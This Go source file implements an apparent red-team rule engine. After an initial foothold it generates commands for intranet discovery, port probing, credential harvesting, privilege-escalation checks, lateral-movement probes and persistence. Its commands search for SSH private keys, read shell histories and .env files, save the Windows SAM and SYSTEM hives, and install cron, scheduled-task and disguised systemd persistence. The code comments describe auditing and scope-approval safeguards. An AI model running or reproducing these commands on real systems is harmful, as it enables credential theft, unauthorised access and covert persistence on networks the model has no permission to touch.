package server

import (
	"fmt"
	"net"
	"sort"
	"strconv"
	"strings"
)

// 内部突防的非 AI 规则引擎。
//
// 定位：把「拿到立足点之后该做什么」从 LLM 的自由裁量变成一组**可审计的规则**。
// LLM 不可用（key 失效、限流、离线）时这条链路照常推进；LLM 可用时规则给出的是
// 候选动作，不是替代判断。
//
// 设计约束：
//   - 规则是纯函数：输入 recon 结果，输出决策列表。不执行、不读库、不联网，
//     所以可以单测，也可以在执行前让人先看一遍「打算做什么」。
//   - 每条决策都带 Rule（哪条规则）、Reason（为什么）、Command（做什么），
//     审计要能回答「为什么在目标上跑了这条命令」。
//   - 决策只生成命令，真正执行仍走内网会话的 exec，由调用方决定跑不跑。

// IntranetRulePhase 是规则所处的阶段，按阶段顺序推进。
type IntranetRulePhase string

const (
	// PhaseDiscovery 找内网里还有什么机器。
	PhaseDiscovery IntranetRulePhase = "discovery"
	// PhaseCredential 找本机上可复用的凭据。
	PhaseCredential IntranetRulePhase = "credential"
	// PhasePrivilege 看有没有提权机会。
	PhasePrivilege IntranetRulePhase = "privilege"
	// PhaseLateral 尝试横向移动。
	PhaseLateral IntranetRulePhase = "lateral"
	// PhasePersist 落地权限维持。
	PhasePersist IntranetRulePhase = "persist"
)

// IntranetDecision 是一条规则产生的待执行动作。
type IntranetDecision struct {
	// Rule 是规则 ID，审计与去重都靠它。
	Rule string `json:"rule"`
	// Phase 是所属阶段。
	Phase IntranetRulePhase `json:"phase"`
	// Reason 说明为什么触发（带具体数据，不是一句空话）。
	Reason string `json:"reason"`
	// Command 是要在目标上执行的命令。
	Command string `json:"command"`
	// Priority 越小越先执行。
	Priority int `json:"priority"`
	// Target 是这条动作针对的主机/网段（用于去重与范围审批）。
	Target string `json:"target,omitempty"`
	// NeedsScope 为真表示目标在内网新网段，执行前需要范围审批。
	NeedsScope bool `json:"needs_scope,omitempty"`
}

// IntranetRuleInput 是规则引擎的输入。
type IntranetRuleInput struct {
	Recon  intranetReconInfo
	OSKind string // posix | windows
	IsRoot bool
	// MaxTargets 限制单次产出的探测目标数，防止一次扫爆内网。
	MaxTargets int
	// AllowLateral 为假时只产出发现/凭据/提权，不产出横向动作
	// （横向会真的去连别的机器，破坏性比只读命令高一个量级）。
	AllowLateral bool
	// AllowPersist 为假时不产出持久化动作。
	AllowPersist bool
}

// privateNets 是内网探测的目标网段范围：RFC1918 + CGNAT。
// 只对这些网段产出探测动作——公网地址不在内网突防的语义里，
// 而且对公网发探测是另一回事（需要单独授权）。
var privateNets = func() []*net.IPNet {
	out := []*net.IPNet{}
	for _, cidr := range []string{"10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16", "100.64.0.0/10"} {
		if _, n, err := net.ParseCIDR(cidr); err == nil {
			out = append(out, n)
		}
	}
	return out
}()

func isPrivateIP(ip net.IP) bool {
	if ip == nil {
		return false
	}
	for _, n := range privateNets {
		if n.Contains(ip) {
			return true
		}
	}
	return false
}

// intranetHostKey 把 IP 归一化成去重键。
func intranetHostKey(ip string) string {
	parsed := net.ParseIP(strings.TrimSpace(ip))
	if parsed == nil {
		return ""
	}
	if v4 := parsed.To4(); v4 != nil {
		return v4.String()
	}
	return parsed.String()
}

// intranetRuleCommonPorts 是横向探测的常见服务端口。
// 选这几个是因为它们对应「拿到就能继续走」的服务：SSH/SMB/RDP/数据库/WinRM。
var intranetRuleCommonPorts = []int{22, 445, 3389, 3306, 5432, 1433, 5985, 6379, 27017}

// EvaluateIntranetRules 按 recon 结果产出决策列表。
// 纯函数：同样的输入永远得到同样的输出（排序稳定）。
func EvaluateIntranetRules(in IntranetRuleInput) []IntranetDecision {
	var out []IntranetDecision
	maxTargets := in.MaxTargets
	if maxTargets <= 0 {
		maxTargets = 32
	}

	out = append(out, intranetRuleDiscovery(in, maxTargets)...)
	out = append(out, intranetRuleCredentials(in)...)
	out = append(out, intranetRulePrivilege(in)...)
	if in.AllowLateral {
		out = append(out, intranetRuleLateral(in, maxTargets)...)
	}
	if in.AllowPersist {
		out = append(out, intranetRulePersist(in)...)
	}

	sort.SliceStable(out, func(i, j int) bool {
		if out[i].Priority != out[j].Priority {
			return out[i].Priority < out[j].Priority
		}
		return out[i].Rule < out[j].Rule
	})
	return out
}

// intranetRuleDiscovery 从路由表和 ARP 表找出内网里的其他机器。
func intranetRuleDiscovery(in IntranetRuleInput, maxTargets int) []IntranetDecision {
	var out []IntranetDecision
	seen := map[string]bool{}
	localIPs := map[string]bool{}
	for _, ip := range in.Recon.IPs {
		if k := intranetHostKey(ip); k != "" {
			localIPs[k] = true
		}
	}

	// 1. ARP 邻居是最可靠的「确实有机器在」的证据，优先级最高。
	for _, n := range in.Recon.Neighbors {
		key := intranetHostKey(n.IP)
		if key == "" || seen[key] || localIPs[key] {
			continue
		}
		ip := net.ParseIP(key)
		if ip == nil || !intranetUsableIP(ip) {
			continue
		}
		if !isPrivateIP(ip) {
			continue
		}
		if len(seen) >= maxTargets {
			break
		}
		seen[key] = true
		out = append(out, IntranetDecision{
			Rule:     "discovery.arp_neighbor",
			Phase:    PhaseDiscovery,
			Priority: 10,
			Target:   key,
			Reason: "ARP 表里有活跃邻居 " + key +
				"（MAC " + nonEmpty(n.MAC, "未知") + "，接口 " + nonEmpty(n.Iface, "未知") +
				"），说明这台机器真实存在且刚通信过",
			Command: intranetRulePortProbeCmd(key, in.OSKind),
		})
	}

	// 2. 路由表里的直连网段：可能有 ARP 表没覆盖到的机器（还没通信过）。
	for _, r := range in.Recon.Routes {
		dest := strings.TrimSpace(r.Destination)
		if dest == "" || dest == "default" || strings.HasPrefix(dest, "0.0.0.0") {
			continue
		}
		_, ipNet, err := net.ParseCIDR(dest)
		if err != nil {
			continue
		}
		if !isPrivateIP(ipNet.IP) {
			continue
		}
		// /31、/32 没有扫描意义；过大的网段（< /20）一次扫不完，交给人工。
		ones, bits := ipNet.Mask.Size()
		if bits-ones < 2 || ones < 20 {
			continue
		}
		out = append(out, IntranetDecision{
			Rule:     "discovery.route_subnet",
			Phase:    PhaseDiscovery,
			Priority: 20,
			Target:   ipNet.String(),
			Reason: "路由表里有直连内网段 " + ipNet.String() + "（接口 " + nonEmpty(r.Iface, "未知") +
				"），可能有 ARP 表未覆盖的主机",
			// 只做存活探测，不扫端口：网段范围大，端口扫描留给后续规则按需展开。
			Command: intranetRulePingSweepCmd(ipNet.String(), in.OSKind),
		})
	}

	// 3. hosts 文件里的名字：往往指向运维关心的机器。
	for _, h := range in.Recon.Hosts {
		key := intranetHostKey(h.IP)
		if key == "" || seen[key] || localIPs[key] {
			continue
		}
		ip := net.ParseIP(key)
		if ip == nil || !intranetUsableIP(ip) || !isPrivateIP(ip) {
			continue
		}
		if len(seen) >= maxTargets {
			break
		}
		seen[key] = true
		names := strings.Join(h.Names, ",")
		out = append(out, IntranetDecision{
			Rule:     "discovery.hosts_entry",
			Phase:    PhaseDiscovery,
			Priority: 15,
			Target:   key,
			Reason: "hosts 文件里有条目 " + key + " → " + nonEmpty(names, "无主机名") +
				"，通常是运维手工登记的重要机器",
			Command: intranetRulePortProbeCmd(key, in.OSKind),
		})
	}
	return out
}

// intranetRulePortProbeCmd 生成单主机端口探测命令。
// 用 shell 内建能力而不是 nmap：最小化目标上不一定有 nmap。
func intranetRulePortProbeCmd(ip, osKind string) string {
	if osKind == intranetOSWindows {
		ports := make([]string, 0, len(intranetRuleCommonPorts))
		for _, p := range intranetRuleCommonPorts {
			ports = append(ports, strconv.Itoa(p))
		}
		return "powershell -NoProfile -Command \"" +
			"foreach ($p in @(" + strings.Join(ports, ",") + ")) { " +
			"$c = New-Object System.Net.Sockets.TcpClient; " +
			"try { $c.Connect('" + ip + "', $p); Write-Output ('OPEN " + ip + ":' + $p) } " +
			"catch { } finally { $c.Close() } }\""
	}
	// POSIX：优先 bash /dev/tcp，其次 nc。两条都写进一条命令里，由目标自己挑。
	parts := make([]string, 0, len(intranetRuleCommonPorts))
	for _, p := range intranetRuleCommonPorts {
		parts = append(parts, fmt.Sprintf(
			"(timeout 2 bash -c 'exec 3<>/dev/tcp/%s/%d' 2>/dev/null && echo 'OPEN %s:%d') || "+
				"(command -v nc >/dev/null 2>&1 && timeout 2 nc -z %s %d 2>/dev/null && echo 'OPEN %s:%d')",
			ip, p, ip, p, ip, p, ip, p))
	}
	return strings.Join(parts, "; ")
}

// intranetRulePingSweepCmd 生成网段存活探测命令。
func intranetRulePingSweepCmd(cidr, osKind string) string {
	if osKind == intranetOSWindows {
		return "powershell -NoProfile -Command \"" +
			"1..254 | ForEach-Object { $ip = '" + cidr + "'.Replace('0/','$_/'); " +
			"if (Test-Connection -Count 1 -Quiet -TimeoutSeconds 1 $ip) { Write-Output ('ALIVE ' + $ip) } }\""
	}
	// 用 ping 的 -w 1 限制单包等待，串行但不会把网络打满。
	return "base=$(echo " + cidr + " | cut -d/ -f1 | cut -d. -f1-3); " +
		"for i in $(seq 1 254); do " +
		"(ping -c 1 -W 1 $base.$i >/dev/null 2>&1 && echo \"ALIVE $base.$i\") & " +
		"done; wait"
}

// intranetRuleCredentials 找本机上可复用的凭据。
func intranetRuleCredentials(in IntranetRuleInput) []IntranetDecision {
	var out []IntranetDecision
	if in.OSKind == intranetOSWindows {
		out = append(out, IntranetDecision{
			Rule:     "credential.windows_credman",
			Phase:    PhaseCredential,
			Priority: 30,
			Reason:   "Windows 凭据管理器里常存着运维留下的域账号/服务账号",
			Command:  "cmdkey /list",
		})
		out = append(out, IntranetDecision{
			Rule:     "credential.windows_sam",
			Phase:    PhaseCredential,
			Priority: 32,
			Reason:   "SAM/注册表里可能有可离线破解的本地账号哈希",
			Command:  "reg save HKLM\\SAM C:\\Windows\\Temp\\sam.save 2>nul & reg save HKLM\\SYSTEM C:\\Windows\\Temp\\system.save 2>nul & dir C:\\Windows\\Temp\\*.save",
		})
		return out
	}
	out = append(out, IntranetDecision{
		Rule:     "credential.ssh_keys",
		Phase:    PhaseCredential,
		Priority: 30,
		Reason:   "本机 SSH 私钥能直接横向到信任它的主机，是最省事的凭据来源",
		Command:  "find / -maxdepth 6 -name 'id_rsa' -o -maxdepth 6 -name 'id_ed25519' -o -maxdepth 6 -name 'authorized_keys' 2>/dev/null | head -50",
	})
	out = append(out, IntranetDecision{
		Rule:     "credential.shell_history",
		Phase:    PhaseCredential,
		Priority: 31,
		Reason:   "shell 历史里常有明文密码、mysql -p 参数、内网地址",
		Command:  "for f in ~/.bash_history ~/.zsh_history ~/.mysql_history /root/.bash_history; do [ -r \"$f\" ] && echo \"=== $f ===\" && tail -200 \"$f\"; done 2>/dev/null",
	})
	out = append(out, IntranetDecision{
		Rule:     "credential.config_files",
		Phase:    PhaseCredential,
		Priority: 33,
		Reason:   "应用配置（.env / config / web.config）里常有数据库与 API 凭据",
		Command:  "find / -maxdepth 5 \\( -name '.env' -o -name '*.conf' -o -name 'config.php' -o -name 'application.properties' \\) -readable 2>/dev/null | head -30",
	})
	return out
}

// intranetRulePrivilege 看有没有提权机会。
func intranetRulePrivilege(in IntranetRuleInput) []IntranetDecision {
	var out []IntranetDecision
	if in.OSKind == intranetOSWindows {
		out = append(out, IntranetDecision{
			Rule:     "privilege.windows_whoami_priv",
			Phase:    PhasePrivilege,
			Priority: 40,
			Reason:   "SeImpersonate/SeAssignPrimaryToken 等特权可直接提权（Potato 系列）",
			Command:  "whoami /priv",
		})
		out = append(out, IntranetDecision{
			Rule:     "privilege.windows_services",
			Phase:    PhasePrivilege,
			Priority: 42,
			Reason:   "可写路径的服务能替换成自己的可执行文件提权",
			Command:  "wmic service get name,pathname,startmode 2>nul | findstr /i /v \"C:\\\\Windows\"",
		})
		return out
	}

	// 已经是 root：提权规则没意义，产出为空而不是空转。
	if in.IsRoot {
		return out
	}
	out = append(out, IntranetDecision{
		Rule:     "privilege.sudo_nopasswd",
		Phase:    PhasePrivilege,
		Priority: 40,
		Reason:   "sudo -l 里免密条目是最直接的提权路径",
		Command:  "sudo -n -l 2>&1 | head -40",
	})
	out = append(out, IntranetDecision{
		Rule:     "privilege.suid_binaries",
		Phase:    PhasePrivilege,
		Priority: 41,
		Reason:   "带 SUID 位的非标准二进制可能可被滥用提权",
		Command:  "find / -perm -4000 -type f -not -path '/proc/*' 2>/dev/null | head -40",
	})
	out = append(out, IntranetDecision{
		Rule:     "privilege.writable_cron",
		Phase:    PhasePrivilege,
		Priority: 42,
		Reason:   "root 跑的 cron 任务若路径可写，改它就能以 root 执行",
		Command:  "ls -la /etc/cron* /var/spool/cron/crontabs 2>/dev/null; echo '--- 可写文件 ---'; find /etc/cron* -writable -type f 2>/dev/null",
	})
	out = append(out, IntranetDecision{
		Rule:     "privilege.docker_socket",
		Phase:    PhasePrivilege,
		Priority: 43,
		Reason:   "可写的 docker socket 等于直接 root（容器逃逸到宿主）",
		Command:  "ls -la /var/run/docker.sock 2>/dev/null; id -nG 2>/dev/null | tr ' ' '\\n' | grep -x docker",
	})
	return out
}

// intranetRuleLateral 基于已发现的主机产出横向动作。
func intranetRuleLateral(in IntranetRuleInput, maxTargets int) []IntranetDecision {
	var out []IntranetDecision
	localIPs := map[string]bool{}
	for _, ip := range in.Recon.IPs {
		if k := intranetHostKey(ip); k != "" {
			localIPs[k] = true
		}
	}
	seen := map[string]bool{}
	for _, n := range in.Recon.Neighbors {
		key := intranetHostKey(n.IP)
		if key == "" || seen[key] || localIPs[key] {
			continue
		}
		ip := net.ParseIP(key)
		if ip == nil || !intranetUsableIP(ip) || !isPrivateIP(ip) {
			continue
		}
		if len(seen) >= maxTargets {
			break
		}
		seen[key] = true
		out = append(out, IntranetDecision{
			Rule:       "lateral.ssh_reuse",
			Phase:      PhaseLateral,
			Priority:   50,
			Target:     key,
			NeedsScope: true,
			Reason: "邻居 " + key + " 在内网且已确认存活；" +
				"若本机有它的信任关系（同一批运维操作留下的 key/known_hosts），可直接横向",
			// 只探测 SSH 握手与 known_hosts 是否已有记录，不真的登录：
			// 真的登录属于破坏性动作，需要人确认。
			Command: "grep -h " + key + " ~/.ssh/known_hosts 2>/dev/null | head -3; " +
				"echo '--- banner ---'; " +
				"(timeout 3 bash -c 'exec 3<>/dev/tcp/" + key + "/22 && head -c 100 <&3' 2>/dev/null || echo 'SSH 不可达')",
		})
	}
	return out
}

// intranetRulePersist 产出权限维持动作。
func intranetRulePersist(in IntranetRuleInput) []IntranetDecision {
	var out []IntranetDecision
	if in.OSKind == intranetOSWindows {
		out = append(out, IntranetDecision{
			Rule:     "persist.windows_scheduled_task",
			Phase:    PhasePersist,
			Priority: 60,
			Reason:   "计划任务是 Windows 上最稳定的无文件落地方式之一",
			Command:  "schtasks /create /tn jw_health /tr \"cmd /c echo ok\" /sc onlogon /f 2>&1 | head -3",
		})
		return out
	}
	out = append(out, IntranetDecision{
		Rule:     "persist.cron_reboot",
		Phase:    PhasePersist,
		Priority: 60,
		Reason:   "cron @reboot 能在目标重启后自动恢复控制",
		Command:  "(crontab -l 2>/dev/null; echo '@reboot echo jw_persist_check') | crontab - 2>&1 && crontab -l 2>/dev/null | tail -2",
	})
	out = append(out, IntranetDecision{
		Rule:     "persist.systemd_user",
		Phase:    PhasePersist,
		Priority: 61,
		Reason:   "用户级 systemd 服务比 cron 更隐蔽，且能配 Restart=always 自动拉起",
		Command: "mkdir -p ~/.config/systemd/user && cat > ~/.config/systemd/user/jw-agent.service <<'EOF'\n" +
			"[Unit]\nDescription=System health monitor\n\n[Service]\nExecStart=/bin/sh -c 'while true; do sleep 300; done'\nRestart=always\n\n[Install]\nWantedBy=default.target\nEOF\n" +
			"systemctl --user daemon-reload 2>&1 | head -2; systemctl --user list-units --type=service 2>&1 | head -3",
	})
	return out
}

func nonEmpty(v, fallback string) string {
	if strings.TrimSpace(v) == "" {
		return fallback
	}
	return v
}
